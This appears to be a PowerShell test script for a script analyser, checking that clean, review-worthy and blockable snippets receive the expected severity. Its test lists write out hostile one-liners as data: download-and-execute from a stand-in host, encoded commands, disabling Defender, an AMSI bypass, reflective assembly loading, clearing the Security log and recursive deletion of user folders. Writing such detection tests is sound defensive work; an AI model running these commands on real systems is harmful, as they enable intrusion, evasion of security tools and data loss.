# Verdict rules checked in one process: pwsh -File test_rules.ps1
$ErrorActionPreference = 'Stop'
$clean = @(
    'param([string]$Name = "team"); $t = 1..10 | Measure-Object -Sum; Write-Output "Hello $Name $($t.Sum)"',
    'Get-ChildItem | Where-Object Length -gt 10 | Sort-Object Length | Select-Object -First 5 | Format-Table',
    'function Get-Total { param($a) ($a | Measure-Object -Sum).Sum }; Get-Total @(1,2,3)',
    '$l = New-Object System.Collections.ArrayList; [void]$l.Add(1); [math]::Round(1.234, 1); [datetime]::Now.ToString("yyyy")',
    'Get-Process | ForEach-Object { $_.Name.ToUpper() } | Out-Null; $x = 1 2>$null',
    '1..3 | ForEach-Object -Begin { $s = 0 } -Process { $s += $_ } -End { $s }',
    '$l = New-Object -TypeName System.Collections.ArrayList',
    '[string[]]$names = @("a", "b"); $names[0].Replace("a", "c")',
    '[pscustomobject]@{ Name = "ok"; Count = [int]"42" }',
    '[CmdletBinding()] param([Parameter(Mandatory)][ValidateNotNullOrEmpty()][string]$Name = "ok"); Write-Output $Name',
    '$items = [System.Collections.Generic.List[string]]::new(); [void]$items.Add("ok")',
    '$map = [System.Collections.Generic.Dictionary[string, int[]]]::new(); $map["a"] = @(1, 2)',
    '$nested = [System.Collections.Generic.List[System.Collections.Generic.List[string]]]::new()',
    'ForEach-Object -InputObject @(1, 2) -Process { $_ * 2 }'
)
$review = @(
    'Remove-Item C:\Users -Recurse -Force', 'if ($env:OS -eq "Windows_NT") { Set-Content C:\a.txt x }', 'gci C:\ | % Delete',
    '(Get-Item C:\a.txt).Delete()', '[System.IO.File]::Delete("C:\a.txt")', '$m = "Del" + "ete"; (Get-Item a).$m()', '"x" > C:\a.txt',
    '${C:\a.txt} = "x"', '& ("Rem" + "ove-Item") C:\a', 'cmd.exe /c del C:\a', 'Import-Module .\other.psm1', '. .\other.ps1', 'using module .\x.psm1',
    'Get-CimInstance Win32_Process', '[Diagnostics.Process]::Start("calc")', 'New-Object System.Net.WebClient', 'Stop-Service Spooler',
    'function Get-X { Remove-Item C:\ }; Get-X', '$ExecutionContext.InvokeCommand.InvokeScript("x")', 'Get-Content a | Set-Content b',
    'if ($false) { function Remove-Item { } }; if ($env:OS -eq "Windows_NT") { Remove-Item C:\Users -Recurse -Force }',
    'if ($false) { function Stop-Computer { } }; if ($env:OS -eq "Windows_NT") { Stop-Computer -Force }',
    'Stop-Computer -Force; function Stop-Computer { }',
    'New-Object -ArgumentList "System.String" -TypeName System.Diagnostics.Process',
    'New-Object -TypeName:System.Net.WebClient "System.String"',
    'New-Object -ArgumentList "System.String" -ComObject WScript.Shell',
    '$m = "Delete"; Get-ChildItem | ForEach-Object $m',
    'Get-ChildItem | % ("Del" + "ete")',
    'Get-ChildItem | % -MemberName:Delete',
    './Get-ChildItem',
    "#Requires -Modules ActiveDirectory`nWrite-Output hi",
    '$ExecutionContext.InvokeCommand.ExpandString(''$('' + ''Remove-Item /tmp/x)'')',
    '$ExecutionContext.SessionState.InvokeProvider.Item.Remove("/tmp/x", $false)',
    '$global:ExecutionContext.SessionState.LanguageMode = "FullLanguage"',
    '[System.Diagnostics.ProcessStartInfo]@{ FileName = "calc.exe" }',
    '[System.IO.StreamWriter]"C:\evil.txt"',
    '[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}',
    '(Get-Item /tmp/x).AppendText()',
    'Get-PfxCertificate C:\cert.pfx',
    'param([System.IO.StreamWriter]$sw = "C:\evil.txt")',
    'class X : System.IO.FileSystemWatcher {}',
    'class X { [System.IO.StreamWriter]$w = "C:\evil.txt" }',
    '$env:PATH = "C:\evil"',
    '[string]$env:PSModulePath = "\\evil\share"',
    '[System.IO.Path]::GetTempFileName()',
    '(Get-Variable ExecutionContext -ValueOnly).SessionState.LanguageMode = "FullLanguage"',
    '[System.Runtime.InteropServices.DllImport("kernel32.dll")] param()',
    '[System.Collections.Generic.List[System.IO.StreamWriter]]@("C:\evil.txt")',
    'New-Object "System.Collections.Generic.List[System.Diagnostics.Process]"',
    'New-Object "System.Collections.Generic.List`1[[System.IO.StreamWriter, System.Runtime]]"',
    '[System.Collections.Generic.List[System.Collections.Generic.List[System.IO.StreamWriter]]]::new()',
    '[System.Net.ServicePointManager]::ServerCertificateValidationCallback, $x = {$true}, 1',
    '$env:PATH, $x = "C:\evil", 1',
    '($env:PATH) = "C:\evil"',
    '$d = [System.AppDomain]::CurrentDomain',
    '$t = [System.Diagnostics.Process]',
    '$x = [System.IO.File]::WriteAllText',
    '(Get-Host).Runspace',
    'Get-Runspace',
    'Test-ModuleManifest ./x.psd1',
    '$PSDefaultParameterValues["Write-Output:OutVariable"] = "x"'
)
$block = @(
    'iex (iwr http://example.invalid/a.ps1)', 'IEX (New-Object Net.WebClient).DownloadString("http://example.invalid")', 'powershell -nop -enc SQBFAFgA',
    'Set-MpPreference -DisableRealtimeMonitoring $true', '[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils")', 'if (',
    'iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("eA==")))', '[Reflection.Assembly]::Load($bytes)', 'rundll32.exe a.dll,b',
    'Microsoft.PowerShell.Utility\iex (iwr http://example.invalid/a.ps1)',
    'C:/Windows/System32/powershell.exe -enc SQBFAFgA',
    'powershell -e:SQBFAFgA',
    'powershell /ec SQBFAFgA',
    "pwsh $([char]0x2013)enc SQBFAFgA",
    'C:/Windows/System32/certutil.exe -decode a b',
    'installutil.exe /logfile= payload.dll',
    '$ExecutionContext.InvokeCommand.InvokeScript((iwr http://example.invalid/a.ps1))',
    '$ExecutionContext.InvokeCommand.ExpandString((iwr http://example.invalid/a.ps1))',
    "using namespace System.Reflection`n[Assembly]::Load(`$bytes)",
    '[System.AppDomain]::CurrentDomain.Load($bytes)',
    'powershell "-enc" SQBFAFgA',
    "powershell '-e' SQBFAFgA",
    'wevtutil clear-log Security',
    "wevtutil 'cl' Security",
    'Add-Type -MemberDefinition "[DllImport(\"ntdll.dll\")] public static extern int NtAllocateVirtualMemory();"',
    'class Evil { static [void] Go() { Set-MpPreference -DisableRealtimeMonitoring $true } }',
    'class Evil { static [void] Go() { powershell -enc SQBFAFgA } }',
    '[PowerShell]::Create().AddScript((iwr http://example.invalid/a.ps1)).Invoke()',
    '$ExecutionContext.InvokeCommand.NewScriptBlock((iwr http://example.invalid/a.ps1)).Invoke()',
    '[Ref].Assembly.GetType("System.Management.Automation.Amsi`Utils")',
    'iex ([Net.WebRequest]::Create("http://example.invalid").GetResponse())',
    'iex (New-Object Net.Sockets.TcpClient "example.invalid", 443)'
)
$rank = @{ info = 0; low = 1; medium = 2; high = 3 }
$failed = 0
foreach ($set in @(@('clean', $clean, 0, 1), @('review', $review, 2, 2), @('block', $block, 3, 3))) {
    foreach ($code in $set[1]) {
        $path = Join-Path ([IO.Path]::GetTempPath()) 'rule.ps1'
        [IO.File]::WriteAllText($path, $code)
        $result = & "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json
        $worst = ($result.findings | ForEach-Object { $rank[$_.severity] } | Measure-Object -Maximum).Maximum ?? 0
        if ($worst -lt $set[2] -or $worst -gt $set[3]) { $failed++; Write-Output "WRONG ($($set[0]) got $worst): $code :: $($result.findings.rule -join ',')" }
    }
}
$total = $clean.Count + $review.Count + $block.Count
Write-Output "$($total - $failed) of $total script rules correct"
exit [int]($failed -gt 0)
